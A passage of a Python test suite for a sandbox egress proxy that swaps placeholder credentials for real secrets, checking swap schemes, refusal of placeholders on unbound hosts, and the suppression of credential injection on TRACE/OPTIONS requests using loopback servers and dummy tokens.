    A generalization of :func:`_proxied_http_get` used by the TRACE /
    OPTIONS and ``Max-Forwards`` tests, where the method and extra headers
    (e.g. ``"Max-Forwards: 0\\r\\n"``) matter.

    :param proxy_port: Loopback TCP port the proxy listens on.
    :param upstream_port: Port of the local capturing upstream.
    :param method: HTTP method to send, e.g. ``"TRACE"`` or ``"OPTIONS"``.
    :param authorization: Raw ``Authorization`` value to send, or ``None``
        to omit the header (the swap-on-access client shape).
    :param extra_headers: Additional header lines, each CRLF-terminated,
        inserted verbatim before the ``Connection: close`` line.
    :returns: The raw response bytes the client received from the proxy.
    """
    reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
    auth_line = f"Authorization: {authorization}\r\n" if authorization is not None else ""
    request = (
        f"{method} http://127.0.0.1:{upstream_port}/probe HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{upstream_port}\r\n"
        f"{auth_line}"
        f"{extra_headers}"
        "Connection: close\r\n"
        "\r\n"
    ).encode("latin-1")
    writer.write(request)
    await writer.drain()
    response = await asyncio.wait_for(reader.read(4096), timeout=5)
    writer.close()
    with contextlib.suppress(Exception):
        await writer.wait_closed()
    return response


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "scheme,username,sent_authorization_tmpl,expected_upstream",
    [
        # bearer: sandbox sends "Bearer <synthetic>"; upstream gets the real secret.
        ("bearer", None, "Bearer {synthetic}", "Bearer real-secret-value"),
        # token (GitHub CLI): sandbox sends "token <synthetic>".
        ("token", None, "token {synthetic}", "token real-secret-value"),
    ],
)
async def test_credential_rewrite_swaps_bearer_and_token(
    ca_paths: tuple[Path, Path, Path],
    scheme: str,
    username: str | None,
    sent_authorization_tmpl: str,
    expected_upstream: str,
) -> None:
    """The proxy swaps a synthetic bearer/token placeholder for the real secret.

    A failure means the rewrite didn't fire (upstream would see the
    synthetic, never the real value) — i.e. the secretless proxy isn't
    actually authenticating the upstream call.
    """
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}abc123"
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme=scheme,
        synthetic=synthetic,
        real_secret="real-secret-value",
        username=username,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization=sent_authorization_tmpl.format(synthetic=synthetic),
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete through proxy: {response[:200]!r}"
    assert len(captured) == 1, "Upstream should have received exactly one request"
    # The upstream MUST receive the REAL secret, formatted per the rule's
    # scheme — proving the synthetic→real swap happened at the proxy.
    assert captured[0].authorization == expected_upstream
    # And the synthetic placeholder must NOT have leaked upstream.
    assert synthetic not in (captured[0].authorization or "")


@pytest.mark.asyncio
async def test_credential_rewrite_swaps_via_refreshing_provider(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A rule with a ``secret_provider`` resolves the live token per swap.

    This is the Databricks-CLI shape: the real bearer expires, so the rule
    carries a provider (not a static secret). The upstream must receive the
    provider's current value, proving ``resolve_secret()`` is called on the
    swap path (and thus long sessions pick up a refreshed token).
    """
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}dbx123"
    calls = {"n": 0}

    def provider() -> str:
        calls["n"] += 1
        return f"live-token-{calls['n']}"

    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        synthetic=synthetic,
        secret_provider=provider,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization=f"Bearer {synthetic}",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    # The provider was invoked and its live token (not the synthetic)
    # reached upstream.
    assert calls["n"] == 1
    assert captured[0].authorization == "Bearer live-token-1"
    assert synthetic not in (captured[0].authorization or "")


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "tls,brokered",
    [(False, False), (True, False), (True, True)],
    ids=["http", "https", "brokered"],
)
async def test_running_proxy_refreshes_after_idle_and_recovers_from_source_failure(
    ca_paths: tuple[Path, Path, Path],
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    caplog: pytest.LogCaptureFixture,
    tls: bool,
    brokered: bool,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    token_file = tmp_path / "private-source-marker"
    token_file.write_text("startup-token")
    clock = Mock(return_value=0.0)
    monkeypatch.setattr(
        "omnigent.inner.credential_proxy.RefreshingSecretProvider",
        partial(RefreshingSecretProvider, clock=clock),
    )
    binding = (
        {"type": "https_bearer", "target": "model.example.com", "env": CODEX_GATEWAY_TOKEN_ENV}
        if brokered
        else {"type": "gh_basic"}
    )
    spec = _parse_credential_proxy(
        [{**binding, "source": {"file": str(token_file), "refresh_interval_seconds": 60}}]
    )
    policy = SandboxPolicy(
        backend_type="linux_bwrap",
        active=True,
        read_roots=[],
        write_roots=[tmp_path / "workspace"],
        write_files=[],
        allow_network=False,
    )
    runtime = prepare_credential_proxy_runtime(spec, parent_env={}, sandbox=policy)
    placeholders = dict(runtime.helper_env_updates)
    captured: list[_CapturedRequest] = []
    upstreams: dict[str, asyncio.Server] = {}
    for host in ("model.example.com",) if brokered else ("github.com", "api.github.com"):
        context = HostCertCache(cert_path, key_path).get_ssl_context(host) if tls else None
        upstreams[host] = await _start_capturing_upstream(captured, context)
    proxy = EgressProxy(
        parse_rules(
            ["POST model.example.com/v1/responses"]
            if brokered
            else ["* github.com/**", "* api.github.com/**"]
        ),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        credential_rewrites=runtime.rewrites,
    )
    port = await proxy.start_tcp()
    resolve = _resolve_to_loopback()

    async def resolve_upstream(host: str, port: int, *args: object, **kwargs: object) -> list:
        if brokered and host in upstreams and port == 443:
            port = upstreams[host].sockets[0].getsockname()[1]
        return await resolve(host, port, *args, **kwargs)

    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", resolve_upstream)

    async def request(host: str, path: str | None = None, *, bare: bool = False) -> bytes:
        upstream_port = 443 if brokered else upstreams[host].sockets[0].getsockname()[1]
        path = path or ("/v1/responses" if brokered else "/probe")
        target = path if tls else f"http://{host}:{upstream_port}{path}"
        auth = ""
        if brokered and not bare:
            auth = f"Authorization: Bearer {placeholders[CODEX_GATEWAY_TOKEN_ENV]}\r\n"
        elif host.startswith("api."):
            auth = f"Authorization: token {placeholders['GH_TOKEN']}\r\n"
        method = "POST" if brokered else "GET"
        headers = (
            f"{method} {target} HTTP/1.1\r\nHost: {host}:{upstream_port}\r\n"
            f"{auth}Content-Length: 0\r\nConnection: close\r\n\r\n"
        ).encode()
        if tls:
            return await asyncio.wait_for(
                asyncio.to_thread(
                    _mitm_client_send_inner,
                    port,
                    f"{host}:{upstream_port}",
                    host,
                    bundle_path,
                    headers,
                ),
                timeout=10,
            )
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        try:
            writer.write(headers)
            await writer.drain()
            return await asyncio.wait_for(reader.read(), timeout=10)
        finally:
            writer.close()
            await writer.wait_closed()

    try:
        if brokered:
            assert b"200 OK" in await request("model.example.com", bare=True)
            assert captured[-1].authorization is None
            assert b"403 Forbidden" in await request("model.example.com", "/v1/models")
            assert len(captured) == 1
            captured.clear()
        clock.return_value = 4 * 3600.0
        token_file.write_text("after-idle")
        for host in upstreams:
            assert b"200 OK" in await request(host)
        expected_basic = base64.b64encode(b"x-access-token:after-idle").decode()
        assert [capture.authorization for capture in captured] == (
            ["Bearer after-idle"] if brokered else [f"Basic {expected_basic}", "token after-idle"]
        )
        token_file.unlink()
        clock.return_value += 60
        for host in upstreams:
            response = await request(host)
            assert b"502 Bad Gateway" in response
            assert b"private-source-marker" not in response
        assert len(captured) == len(upstreams)
        assert "private-source-marker" not in caplog.text
        token_file.write_text("recovered")
        assert b"200 OK" in await request("model.example.com" if brokered else "api.github.com")
        assert captured[-1].authorization == (
            "Bearer recovered" if brokered else "token recovered"
        )
        assert runtime.helper_env_updates == placeholders
    finally:
        await proxy.stop()
        for upstream in upstreams.values():
            upstream.close()
            await upstream.wait_closed()


@pytest.mark.parametrize("host", ["api.cursor.com", "api2.cursor.sh", "agent.cursor.sh"])
def test_credential_rewrite_accepts_shared_synthetic_on_configured_hosts(
    ca_paths: tuple[Path, Path, Path], host: str
) -> None:
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}cursor"
    rules = [
        CredentialRewriteRule(
            host=allowed_host,
            scheme="bearer",
            synthetic=synthetic,
            real_secret="real-cursor-secret",
        )
        for allowed_host in ("api.cursor.com", "api2.cursor.sh", "agent.cursor.sh")
    ]
    proxy = EgressProxy(
        parse_rules(["* api.cursor.com/**", "* api2.cursor.sh/**", "* agent.cursor.sh/**"]),
        cert_path,
        key_path,
        credential_rewrites=rules,
    )

    result = proxy._rewrite_authorization(
        method="POST",
        host=host,
        headers_raw=f"Authorization: Bearer {synthetic}\r\n\r\n".encode(),
    )

    assert result.error is None
    assert b"Authorization: Bearer real-cursor-secret" in result.headers
    assert synthetic.encode() not in result.headers


@pytest.mark.asyncio
async def test_credential_rewrite_swaps_basic_password(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A Basic-auth synthetic password is swapped for the real secret upstream.

    Covers the git_https / https_basic shape where the synthetic lives in
    the password field of ``Basic base64(user:pass)``.
    """
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}basicpw"
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="basic",
        synthetic=synthetic,
        real_secret="gho_realtoken",
        username="x-access-token",
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    sent = "Basic " + base64.b64encode(f"x-access-token:{synthetic}".encode()).decode()
    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization=sent,
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    # Exactly one upstream request — the proxy forwarded once, not 0
    # (dropped) or >1 (retried/duplicated).
    assert len(captured) == 1
    received = captured[0].authorization or ""
    assert received.startswith("Basic ")
    decoded = base64.b64decode(received.split(" ", 1)[1]).decode()
    # The real token reaches upstream in the password field, behind the
    # configured username — the synthetic must be gone.
    assert decoded == "x-access-token:gho_realtoken"
    assert synthetic not in decoded


@pytest.mark.asyncio
async def test_credential_rewrite_rejects_synthetic_on_wrong_host(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A placeholder bound to one host is refused (403) when sent to another.

    This is the leak guard: a compromised sandbox must not be able to
    relay its synthetic placeholder to an attacker-controlled host. If the
    binding check regressed, the proxy would forward the request and the
    upstream would receive a (swapped) real secret — a credential
    exfiltration. The test asserts the request is 403'd and the upstream
    is never contacted.
    """
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}boundelsewhere"
    # Rule binds the synthetic to a DIFFERENT host than the request target.
    rule = CredentialRewriteRule(
        host="api.github.com",
        scheme="bearer",
        synthetic=synthetic,
        real_secret="real-secret-value",
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization=f"Bearer {synthetic}",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    # 403 = the proxy refused to forward the cross-host placeholder.
    assert b"403 Forbidden" in response, (
        f"Synthetic bound to api.github.com MUST be refused on 127.0.0.1. Got: {response[:200]!r}"
    )
    # The upstream must NEVER have been reached — no swapped secret leaked.
    assert captured == []


@pytest.mark.asyncio
async def test_credential_rewrite_passes_through_non_synthetic(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A real (non-synthetic) Authorization header is forwarded untouched.

    Ensures the rewrite only acts on this proxy's own placeholders and
    never mangles a legitimate token a tool sends directly.
    """
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        synthetic=f"{SYNTHETIC_CREDENTIAL_PREFIX}unused",
        real_secret="real-secret-value",
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization="Bearer a-users-own-real-token",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response
    # Exactly one forwarded request (not dropped, not duplicated).
    assert len(captured) == 1
    # Non-synthetic header forwarded verbatim — no accidental rewrite.
    assert captured[0].authorization == "Bearer a-users-own-real-token"


@pytest.mark.asyncio
async def test_credential_rewrite_injects_on_access_without_header(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """Swap-on-access: a bare request to a bound host gets the real credential.

    This is the default model — the entry injected nothing into the
    sandbox (``synthetic=None``), so the request arrives with no
    ``Authorization`` header and the proxy attaches the real credential on
    the way out. If injection regressed, the upstream would receive no
    ``Authorization`` header (``None``) and authenticate as nobody.
    """
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        real_secret="real-secret-value",
        synthetic=None,
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_get(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            authorization=None,
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    # The proxy synthesized the Authorization header from the rule — the
    # client sent none.
    assert captured[0].authorization == "Bearer real-secret-value"


@pytest.mark.asyncio
async def test_brokered_rule_needs_placeholder_and_https(
    ca_paths: tuple[Path, Path, Path],
    tmp_path: Path,
) -> None:
    cert_path, key_path, _ = ca_paths
    workspace = tmp_path / "workspace"
    workspace.mkdir()
    token_file = tmp_path / "model-token"
    token_file.write_text("real-secret-value")
    runtime = prepare_credential_proxy_runtime(
        CredentialProxySpec(
            entries=[
                CredentialProxyEntry(
                    host="127.0.0.1",
                    scheme="bearer",
                    source=CredentialSourceSpec(
                        kind="file", path=str(token_file), refresh_interval_seconds=300
                    ),
                    inject_env=[CODEX_GATEWAY_TOKEN_ENV],
                )
            ]
        ),
        parent_env={},
        sandbox=SandboxPolicy(
            backend_type="darwin_seatbelt",
            active=True,
            read_roots=[workspace],
            write_roots=[],
            write_files=[],
            allow_network=False,
        ),
        cwd=workspace,
    )
    rule = runtime.rewrites[0]
    assert not rule.inject_on_missing
    assert rule.https_only
    assert rule.required_tls_port == 443
    assert rule.synthetic == runtime.helper_env_updates[CODEX_GATEWAY_TOKEN_ENV]
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules(["POST 127.0.0.1/v1/responses"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
        request = (
            f"POST http://127.0.0.1:{upstream_port}/v1/responses HTTP/1.1\r\n"
            f"Host: 127.0.0.1:{upstream_port}\r\n"
            f"Authorization: Bearer {rule.synthetic}\r\n"
            "Content-Length: 0\r\n\r\n"
        )
        writer.write(request.encode())
        await writer.drain()
        response = await reader.read()
        writer.close()
        await writer.wait_closed()
        assert b"403 Forbidden" in response
        assert captured == []
        reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
        writer.write(b"CONNECT 127.0.0.1:80 HTTP/1.1\r\nHost: 127.0.0.1:80\r\n\r\n")
        await writer.drain()
        response = await reader.read()
        writer.close()
        await writer.wait_closed()
        assert b"403 Forbidden" in response
        assert captured == []
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


# ---------------------------------------------------------------------------
# Credential injection is refused on loopback/diagnostic verbs (TRACE /
# OPTIONS) and the proxy is a conformant Max-Forwards intermediary. TRACE
# reflects the request back to the caller, so injecting a bound-host secret
# there would echo it straight into the sandbox — the leak this hardening
# closes. The guard is independent of the allowlist: even a permissive
# ``* host/**`` rule never attaches (or swaps in) the real credential on
# these verbs.
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
@pytest.mark.parametrize("method", ["TRACE", "OPTIONS"])
async def test_credential_not_injected_on_loopback_method(
    ca_paths: tuple[Path, Path, Path],
    method: str,
) -> None:
    """Swap-on-access never fires on TRACE / OPTIONS.

    A bare request to a bound host would normally get the real credential
    attached (see ``test_credential_rewrite_injects_on_access_without_header``).
    On a loopback/diagnostic verb it must NOT — the upstream must receive
    no ``Authorization`` header at all. A regression here would let a TRACE
    reflect the injected secret back into the sandbox.
    """
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        real_secret="real-secret-value",
        synthetic=None,
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        # No Max-Forwards header, so the request is forwarded to the
        # upstream (the termination path is covered separately) — letting
        # us assert on exactly what crossed the proxy boundary.
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method=method,
            authorization=None,
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    assert captured[0].method == method
    # The real credential was NOT injected on the loopback/diagnostic verb.
    assert captured[0].authorization is None
    assert b"real-secret-value" not in response


@pytest.mark.asyncio
@pytest.mark.parametrize("method", ["TRACE", "OPTIONS"])
async def test_synthetic_not_swapped_on_loopback_method(
    ca_paths: tuple[Path, Path, Path],
    method: str,
) -> None:
    """A synthetic placeholder is NOT upgraded to the real secret on TRACE / OPTIONS.

    Even for the correct bound host, the placeholder swap is suppressed on
    these verbs. The (harmless, fake) placeholder passes through unchanged;
    the real secret is never emitted, so a reflected TRACE can only echo a
    dummy value.
    """
    cert_path, key_path, _ = ca_paths
    synthetic = f"{SYNTHETIC_CREDENTIAL_PREFIX}loopbackplaceholder"
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        synthetic=synthetic,
        real_secret="real-secret-value",
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method=method,
            authorization=f"Bearer {synthetic}",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    # The placeholder passed through untouched — never swapped for the real
    # secret on a loopback/diagnostic verb.
    assert captured[0].authorization == f"Bearer {synthetic}"
    assert "real-secret-value" not in (captured[0].authorization or "")


@pytest.mark.asyncio
async def test_max_forwards_zero_terminates_trace_at_proxy(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """TRACE with ``Max-Forwards: 0`` is answered by the proxy, not forwarded.

    RFC 7231 §5.1.2: an intermediary that receives ``Max-Forwards: 0`` on
    TRACE MUST act as the final recipient. The proxy replies 200
    ``message/http`` and never contacts the upstream — so credential
    injection (which runs on the forward path) can't fire, and the
    reflected body carries no secret.
    """
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        real_secret="real-secret-value",
        synthetic=None,
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method="TRACE",
            authorization=None,
            extra_headers="Max-Forwards: 0\r\n",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Proxy did not answer TRACE: {response[:200]!r}"
    assert b"message/http" in response
    # The upstream was never contacted — the request stopped at the proxy.
    assert captured == []
    # The reflected request line is echoed, and no injected secret appears.
    assert b"TRACE /probe HTTP/1.1" in response
    assert b"real-secret-value" not in response


@pytest.mark.asyncio
async def test_max_forwards_zero_terminates_options_at_proxy(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """OPTIONS with ``Max-Forwards: 0`` is answered by the proxy with ``Allow``.

    The proxy responds as the final recipient (200 with an ``Allow``
    header advertising its options) and never forwards upstream.
    """
    cert_path, key_path, _ = ca_paths
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method="OPTIONS",
            extra_headers="Max-Forwards: 0\r\n",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Proxy did not answer OPTIONS: {response[:200]!r}"
    assert b"Allow:" in response
    assert captured == []


@pytest.mark.asyncio
async def test_max_forwards_positive_is_decremented_on_forward(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """A positive ``Max-Forwards`` on TRACE is decremented before forwarding.

    RFC 7231 §5.1.2: when the value is greater than zero the intermediary
    forwards with the value reduced by one. The upstream must therefore see
    ``Max-Forwards: 2`` for a request that arrived with ``3``.
    """
    cert_path, key_path, _ = ca_paths
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method="TRACE",
            extra_headers="Max-Forwards: 3\r\n",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    assert captured[0].method == "TRACE"
    # Decremented by exactly one on the forwarded request.
    assert captured[0].max_forwards == "2"


@pytest.mark.asyncio
async def test_max_forwards_ignored_on_non_applicable_method(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """``Max-Forwards`` on a GET is ignored, and injection still fires.

    The header only governs TRACE / OPTIONS (RFC 7231 §5.1.2). A GET
    carrying ``Max-Forwards`` must be forwarded unchanged (value intact),
    and swap-on-access credential injection must still run — proving the
    Max-Forwards machinery didn't disturb the normal forward path.
    """
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        real_secret="real-secret-value",
        synthetic=None,
        username=None,
    )
    captured: list[_CapturedRequest] = []
    upstream = await _start_capturing_upstream(captured)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        block_private_destinations=False,
        credential_rewrites=[rule],
    )
    proxy_port = await proxy.start_tcp()
    try:
        response = await _proxied_http_request(
            proxy_port=proxy_port,
            upstream_port=upstream_port,
            method="GET",
            authorization=None,
            extra_headers="Max-Forwards: 5\r\n",
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()

    assert b"200 OK" in response, f"Request did not complete: {response[:200]!r}"
    assert len(captured) == 1
    # Value forwarded untouched (not decremented) on a non-applicable verb.
    assert captured[0].max_forwards == "5"
    # And normal swap-on-access injection still happened.
    assert captured[0].authorization == "Bearer real-secret-value"


# ---------------------------------------------------------------------------
# Unit coverage for the Max-Forwards / no-inject helpers (no network).
# ---------------------------------------------------------------------------


def test_apply_max_forwards_ignores_non_applicable_method() -> None:
    """Non TRACE/OPTIONS methods bypass Max-Forwards entirely (headers unchanged)."""
    headers = b"Host: example.com\r\nMax-Forwards: 3\r\n\r\n"
    terminate, out = EgressProxy._apply_max_forwards("GET", headers)
    assert terminate is False
    assert out == headers


def test_apply_max_forwards_missing_header_forwards_unchanged() -> None:
    """A TRACE without Max-Forwards is forwarded as a transparent hop."""
    headers = b"Host: example.com\r\n\r\n"
    terminate, out = EgressProxy._apply_max_forwards("TRACE", headers)
    assert terminate is False
    assert out == headers


def test_apply_max_forwards_zero_terminates() -> None:
    """Max-Forwards: 0 halts the request at the proxy."""
    headers = b"Host: example.com\r\nMax-Forwards: 0\r\n\r\n"
    terminate, _out = EgressProxy._apply_max_forwards("TRACE", headers)
    assert terminate is True


def test_apply_max_forwards_positive_decrements() -> None:
    """A positive Max-Forwards is decremented by one on the forwarded block."""
    headers = b"Host: example.com\r\nMax-Forwards: 4\r\n\r\n"
    terminate, out = EgressProxy._apply_max_forwards("OPTIONS", headers)
    assert terminate is False
    assert b"Max-Forwards: 3" in out
    assert b"Max-Forwards: 4" not in out


def test_apply_max_forwards_malformed_terminates() -> None:
    """A malformed Max-Forwards is treated as exhausted (fail closed)."""
    headers = b"Host: example.com\r\nMax-Forwards: notanumber\r\n\r\n"
    terminate, _out = EgressProxy._apply_max_forwards("TRACE", headers)
    assert terminate is True


def test_build_trace_echo_strips_sensitive_headers() -> None:
    """The reflected TRACE body echoes the request but drops secret-bearing headers."""
    request_line = b"TRACE /path HTTP/1.1\r\n"
    headers = (
        b"Host: example.com\r\n"
        b"Authorization: Bearer super-secret\r\n"
        b"Cookie: session=abc\r\n"
        b"Proxy-Authorization: Basic zzz\r\n"
        b"User-Agent: probe\r\n"
        b"\r\n"
    )
    body = EgressProxy._build_trace_echo(request_line, headers)
    assert b"TRACE /path HTTP/1.1" in body
    assert b"Host: example.com" in body
    assert b"User-Agent: probe" in body
    # None of the secret-bearing headers (or their values) survive.
    assert b"Authorization" not in body
    assert b"super-secret" not in body
    assert b"Cookie" not in body
    assert b"session=abc" not in body
    assert b"Proxy-Authorization" not in body


@pytest.mark.parametrize("method", ["TRACE", "OPTIONS", "trace", "options"])
def test_rewrite_authorization_skips_forbidden_methods(
    ca_paths: tuple[Path, Path, Path],
    method: str,
) -> None:
    """``_rewrite_authorization`` never injects on TRACE / OPTIONS (any case)."""
    cert_path, key_path, _ = ca_paths
    rule = CredentialRewriteRule(
        host="127.0.0.1",
        scheme="bearer",
        real_secret="real-secret-value",
        synthetic=None,
        username=None,
    )
    proxy = EgressProxy(
        parse_rules(["* 127.0.0.1/**"]),
        cert_path,
        key_path,
        credential_rewrites=[rule],
    )
    headers = b"Host: 127.0.0.1\r\n\r\n"
    result = proxy._rewrite_authorization(method=method, host="127.0.0.1", headers_raw=headers)
    assert result.error is None
    assert b"Authorization" not in result.headers
    assert b"real-secret-value" not in result.headers


# ---------------------------------------------------------------------------
# Single-shot upstream framing (Connection: close) and shutdown draining.
#
# Regression coverage for the git-over-proxy hang: the proxy serves one
# inner request per upstream connection and relays by reading to EOF, so a
# keep-alive upstream would park the relay until its 60 s timeout and a
# pipelining client (git's libcurl: unauth /info/refs -> 401 -> auth retry
# on the same tunnel) would stall. ``_force_connection_close`` makes every
